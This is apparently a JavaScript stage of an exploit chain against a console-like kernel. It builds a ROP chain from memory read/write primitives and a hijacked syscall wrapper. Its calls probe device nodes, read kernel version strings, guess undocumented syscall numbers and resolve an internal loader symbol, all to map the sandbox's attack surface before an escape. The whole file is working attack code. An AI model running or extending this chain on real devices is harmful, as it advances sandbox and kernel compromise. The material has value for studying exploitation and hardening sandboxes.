// Sandbox attack-surface probe, Batch 2 (Phase 1).
//
// Batch 1 showed that /dev/null, stat("/"), mmap, socket, socketpair and
// numeric sysctl work, while dlsym failed and syscall 0x2a is not the usable
// pipe ABI. This batch:
//   - retests the device paths from the early log;
//   - reads KERN_OSRELEASE and KERN_VERSION;
//   - tests fcntl/setsockopt on the socket fd and three nearby pipe numbers;
//   - puts dlsym last so the fallback POC_ERRNO belongs to it.
//
// The chain starts with socket(), so the socket fd is expected to be 5 as in
// Batch 1. If fds differ, the fcntl/setsockopt rows return EBADF and we adjust.
// Keep the batch small: the ROP chain lives in a fixed 0x1800 window.

globalThis.PROBE_OUTPUTS = [];

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function probe_syscall(tag, id, args) {
  const call = poc_syscall(id, args);
  call.tag = tag;
  return call;
}

function probe_call(tag, address, args) {
  const call = poc_call(address, args);
  call.tag = tag;
  return call;
}

function probe_output(tag, addr, length) {
  globalThis.PROBE_OUTPUTS.push({ tag: tag, addr: addr, length: length });
  return addr;
}

function probe_mib(values) {
  const addr = malloc(values.length * 4);
  for (let i = 0; i < values.length; i++) write32(addr + i * 4, values[i]);
  return addr;
}

function probe_size(value) {
  const addr = malloc(8);
  write64(addr, value);
  return addr;
}

function poc_run() {
  const calls = [];
  const sys = (tag, id, args) => {
    calls.push(probe_syscall(tag, id, args));
  };

  // Create the socket first so it keeps fd 5, then exercise its fd.
  sys('socket_inet', SYSCALL.socket, [AF_INET, SOCK_STREAM, 0]);

  const enable = malloc(4);
  write32(enable, 1);
  sys('fcntl_getfd_5', SYSCALL.fcntl, [5, 1]); // F_GETFD
  sys('setsockopt_reuseaddr_5', SYSCALL.setsockopt, [5, SOL_SOCKET, SO_REUSEADDR, enable, 4]);

  // Device surface. Each successful open returns a new fd.
  const devzero = alloc_string('/dev/zero');
  sys('open_dev_zero', SYSCALL.open, [devzero, O_RDONLY]);

  const devrandom = alloc_string('/dev/urandom');
  sys('open_dev_urandom', SYSCALL.open, [devrandom, O_RDONLY]);

  const devbpf = alloc_string('/dev/bpf');
  sys('open_dev_bpf', SYSCALL.open, [devbpf, O_RDONLY]);

  const devdri = alloc_string('/dev/dri/card0');
  sys('open_dev_dri_card0', SYSCALL.open, [devdri, O_RDONLY]);

  const devion = alloc_string('/dev/ion');
  sys('open_dev_ion', SYSCALL.open, [devion, O_RDONLY]);

  const devgpu = alloc_string('/dev/gpu');
  sys('open_dev_gpu', SYSCALL.open, [devgpu, O_RDONLY]);

  // Kernel version surface.
  const release_mib = probe_mib([1, 2]); // CTL_KERN / KERN_OSRELEASE
  const release_buf = malloc(0x100);
  const release_len = probe_size(0x100);
  sys('sysctl_kern_osrelease', SYSCALL.sysctl, [release_mib, 2, release_buf, release_len, 0, 0]);
  probe_output('sysctl_osrelease', release_buf, 0x40);
  probe_output('sysctl_osrelease_len', release_len, 8);

  const version_mib = probe_mib([1, 3]); // CTL_KERN / KERN_VERSION
  const version_buf = malloc(0x100);
  const version_len = probe_size(0x100);
  sys('sysctl_kern_version', SYSCALL.sysctl, [version_mib, 2, version_buf, version_len, 0, 0]);
  probe_output('sysctl_version', version_buf, 0x40);
  probe_output('sysctl_version_len', version_len, 8);

  // Nearby numbers for the real pipe syscall. 0x2a returned 10 without writing
  // its fd pair, so test the next three numbers.
  const fds43 = malloc(8);
  sys('pipe_0x2b', 0x2b, [fds43]);
  probe_output('pipe_fds_0x2b', fds43, 8);

  const fds44 = malloc(8);
  sys('pipe_0x2c', 0x2c, [fds44]);
  probe_output('pipe_fds_0x2c', fds44, 8);

  const fds45 = malloc(8);
  sys('pipe_0x2d', 0x2d, [fds45]);
  probe_output('pipe_fds_0x2d', fds45, 8);

  // Loader surface last: the fallback POC_ERRNO then belongs to dlsym.
  const sym = alloc_string('sceKernelGetModuleListInternal');
  const dlsym_out = malloc(8);
  sys('dlsym_module_list', SYSCALL.dlsym, [LIBKERNEL_HANDLE, sym, dlsym_out]);
  probe_output('dlsym_out', dlsym_out, 8);

  calls.push(probe_call('errno', native_context.targets.errno_fn, []));
  return calls;
}
